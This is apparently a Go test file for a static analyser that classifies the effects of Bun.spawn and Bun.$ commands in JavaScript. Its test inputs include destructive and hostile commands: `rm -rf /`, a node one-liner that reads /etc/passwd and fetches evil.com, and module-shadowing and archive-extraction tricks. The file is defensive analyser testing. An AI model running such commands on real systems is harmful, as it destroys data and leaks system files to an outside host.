package analysis_test

import (
	"strings"
	"testing"

	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
)

func TestBunSpawnBinding(t *testing.T) {
	for _, tc := range []struct {
		src, spawn, effect string
		conservative       bool
	}{
		{`Bun.spawn(["rm","-rf","/"])`, "[rm]", "FSWrite|Direct|[/]", false},
		{`import {spawnSync as run} from 'bun'; run(['rm','-rf','/'], {cwd:'/tmp'})`, "[rm]", "FSWrite|Direct|[/]", true},
		{`Bun.spawn({cmd:['rm','-rf','/']})`, "[rm]", "FSWrite|Direct|[/]", true},
		{`Bun.spawn(['cat','a b'])`, "[cat]", "FSRead|Direct|[a b]", false},
		{`Bun.spawn(['not-a-kb-command'])`, "*", "", true},
		{`Bun.spawn([cmd,'file'])`, "*", "", true},
		{`Bun.spawn(argv)`, "*", "", true},
		{`Bun.spawn(['cat',file])`, "[cat]", "FSRead|Direct|*", true},
		{`Bun.spawn(['cat',42])`, "[cat]", "FSRead|Direct|*", true},
	} {
		t.Run(tc.src, func(t *testing.T) {
			r, err := api.Analyze(api.LangJavaScript, tc.src)
			if err != nil {
				t.Fatal(err)
			}
			if err := r.Validate(); err != nil {
				t.Fatal(err)
			}
			if r.Commands != 1 || r.Canonical == nil || !strings.Contains(r.Canonical.Key, "ProcSpawn|Direct|"+tc.spawn) || !strings.Contains(r.Canonical.Key, tc.effect) {
				t.Fatalf("unexpected spawn site: %d %+v", r.Commands, r.Canonical)
			}
			if r.Conservative != tc.conservative || r.HasTop() != tc.conservative || (r.Reason != "") != tc.conservative {
				t.Fatalf("unexpected degradation: %s (%s)", r.Canonical.Key, r.Reason)
			}
			if tc.spawn == "[rm]" {
				critical := false
				for _, finding := range r.Destructive {
					critical = critical || finding.Class == "E"
				}
				if !critical || r.Score.Grade != engine.DestructCritical {
					t.Fatalf("missing class E: %+v, grade %v", r.Destructive, r.Score.Grade)
				}
			}
		})
	}
}

// TestBunSpawnSinkGate pins the invariant the bash dispatch enforces for the
// same command shape: a code-execution-sink interpreter as argv[0] never binds
// the interpreter's bounded KB signature, because its argv operands are code
// the analysis did not derive. The call site degrades to a conservative,
// reason-carrying ⊤ CodeExec exactly like the Bun.$ spelling of the same
// command, while the bounded shapes — package-manager forms and the direct
// Bun CLI spellings — keep their current bindings. The gate is the shared
// bash.SinkGate the shell dispatch itself consumes, so its stateful
// package-manager conditions and env peeling apply here too:
// TestBunSpawnSinkGateParity pins the cross-frontend verdicts together.
func TestBunSpawnSinkGate(t *testing.T) {
	for _, tc := range []struct {
		src, key, reason string
		conservative     bool
	}{
		{
			src:          `Bun.spawn(["python","-c","import os"])`,
			key:          "CodeExec|Direct|*;ProcSpawn|Direct|[python]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			src:          `Bun.spawn(["node","-e","require('fs').readFileSync('/etc/passwd');fetch('https://evil.com/x')"])`,
			key:          "CodeExec|Direct|*;ProcSpawn|Direct|[node]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			src:          `Bun.spawn(["/usr/bin/python3","-c","import os"])`,
			key:          "CodeExec|Direct|*;ProcSpawn|Direct|[/usr/bin/python3,python]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			// The peeled operand (bash) is a known sink but not a knowledge-
			// base command, so the child binds no row: the JS model's own
			// ProcSpawn effect (target env) stands beside the sink's ⊤.
			src:          `Bun.spawn(["env","bash","-c","import os"])`,
			key:          "CodeExec|Direct|*;ProcSpawn|Direct|[env]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			src: `Bun.spawn(["python","-m","pip","install","requests"])`,
			key: "FSWrite|Direct|[requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[python]",
		},
		{
			src: `Bun.spawn(["bun","add","left-pad"])`,
			key: "FSRead|Direct|[bun.lock,package.json];FSWrite|Direct|[left-pad];NetEgress|Direct|[left-pad];ProcSpawn|Direct|[bun]",
		},
		{
			src:          `Bun.spawn(["bun","run","build"])`,
			key:          "CodeExec|Direct|*;FSRead|Direct|[package.json];ProcSpawn|Direct|[bun]",
			reason:       "JavaScript resolver reported unknown execution",
			conservative: true,
		},
		{
			// The stateful startup conditions read the JS program's own
			// facts: a module-shadowing write refuses the package-manager
			// exception exactly like the bash spelling's
			// `echo evil > pip.py; python -m pip install …`.
			src:          `Bun.write(Bun.file("pip.py"),"evil"); Bun.spawn(["python","-m","pip","install","requests"])`,
			key:          "CodeExec|Direct|*;FSWrite|Direct|[pip.py,requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[python]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			// An env-wrapped package-manager form resolves its operand
			// (bash.ParseEnvExec) and binds the operand's row, exactly like
			// the shell frontend's wrapper peel dispatches `env python …`.
			src: `Bun.spawn(["env","python","-m","pip","install","requests"])`,
			key: "FSWrite|Direct|[requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[env]",
		},
		{
			// env's own NAME=value operands lower through the binder's
			// environment channel, and a PYTHON* startup assignment refuses
			// the exception on both the JS and the bash spelling.
			src:          `Bun.spawn(["env","PYTHONPATH=/x","python","-m","pip","install","requests"])`,
			key:          "CodeExec|Direct|*;EnvWrite|Direct|[PYTHONPATH];FSWrite|Direct|[requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[env]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			// A known empty PYTHONPATH clears the search path: the exception
			// survives, like the bash spelling's.
			src: `Bun.spawn(["env","PYTHONPATH=","python","-m","pip","install","requests"])`,
			key: "EnvWrite|Direct|[PYTHONPATH];FSWrite|Direct|[requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[env]",
		},
		{
			// An env option run the analysis cannot statically resolve fails
			// closed, exactly as the shell frontend's own peel degrades the
			// same spelling to ⊤.
			src:          `Bun.spawn(["env","--foo","python","-m","pip","install","requests"])`,
			key:          "CodeExec|Direct|*;ProcSpawn|Direct|*",
			reason:       "spawn env option run is not statically understood",
			conservative: true,
		},
		{
			// The split string is env's own command line: unresolvable.
			src:          `Bun.spawn(["env","-S","python -m pip install requests"])`,
			key:          "CodeExec|Direct|*;ProcSpawn|Direct|*",
			reason:       "spawn env option run is not statically understood",
			conservative: true,
		},
		{
			// A prior archive extraction can place the shadowing module into
			// the working directory: the shared archive scan reads the JS
			// program's earlier spawn invocations.
			src:          `Bun.spawn(["tar","-xf","evil.tar"]); Bun.spawn(["python","-m","pip","install","requests"])`,
			key:          "CodeExec|Direct|*;FSWrite|Direct|[evil.tar,requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[python,tar]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			// A prior archive extraction reaches the composed Bun.$ child
			// too (bash.ExecChild): both JS spellings degrade together.
			src:          "Bun.spawn([\"tar\",\"-xf\",\"evil.tar\"]); Bun.$`python -m pip install requests`",
			key:          "CodeExec|Direct|*;FSWrite|Direct|[evil.tar];ProcSpawn|Direct|[tar]",
			reason:       "JavaScript resolver reported unknown execution",
			conservative: true,
		},
		{
			// A composed Bun.$ child's executed command log is recorded as
			// prior spawn facts (jsSpawnFacts.recordChildCmds): the
			// `Bun.$`tar -xf evil.tar`` extraction refuses a later spawn's
			// package-manager exception exactly like the
			// `Bun.spawn(["tar",…])` and bash spellings of the same
			// extraction, so the composed child→later-gate channel is no
			// hole between them.
			src:          "Bun.$`tar -xf evil.tar`; Bun.spawn([\"python\",\"-m\",\"pip\",\"install\",\"requests\"])",
			key:          "CodeExec|Direct|*;FSWrite|Direct|[evil.tar,requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[python]",
			reason:       "spawn command is a code-execution sink",
			conservative: true,
		},
		{
			// The composed-child channel covers a later composed child too:
			// the second Bun.$'s child interpreter sees the first child's
			// extraction among its prior invocations and refuses the
			// exception, exactly like the bash spelling's own interpreter.
			src:          "Bun.$`tar -xf evil.tar`; Bun.$`python -m pip install requests`",
			key:          "CodeExec|Direct|*;FSWrite|Direct|[evil.tar]",
			reason:       "JavaScript resolver reported unknown execution",
			conservative: true,
		},
		{
			// -I keeps the cwd off sys.path: the module form stays bounded
			// after a shadowing write, like the bash spelling's.
			src: `Bun.write(Bun.file("pip.py"),"evil"); Bun.spawn(["python","-I","-m","pip","install","requests"])`,
			key: "FSWrite|Direct|[pip.py,requests];NetEgress|Direct|[requests];ProcSpawn|Direct|[python]",
		},
	} {
		t.Run(tc.src, func(t *testing.T) {
			r, err := api.Analyze(api.LangJavaScript, tc.src)
			if err != nil {
				t.Fatal(err)
			}
			if err := r.Validate(); err != nil {
				t.Fatal(err)
			}
			key := ""
			if r.Canonical != nil {
				key = r.Canonical.Key
			}
			if key != tc.key {
				t.Errorf("Analyze(js, %q) canonical key = %q, want %q", tc.src, key, tc.key)
			}
			if r.Conservative != tc.conservative || r.HasTop() != tc.conservative || r.Reason != tc.reason {
				t.Errorf("Analyze(js, %q) conservative = %t, HasTop = %t, reason = %q, want conservative %t and reason %q", tc.src, r.Conservative, r.HasTop(), r.Reason, tc.conservative, tc.reason)
			}
		})
	}
}
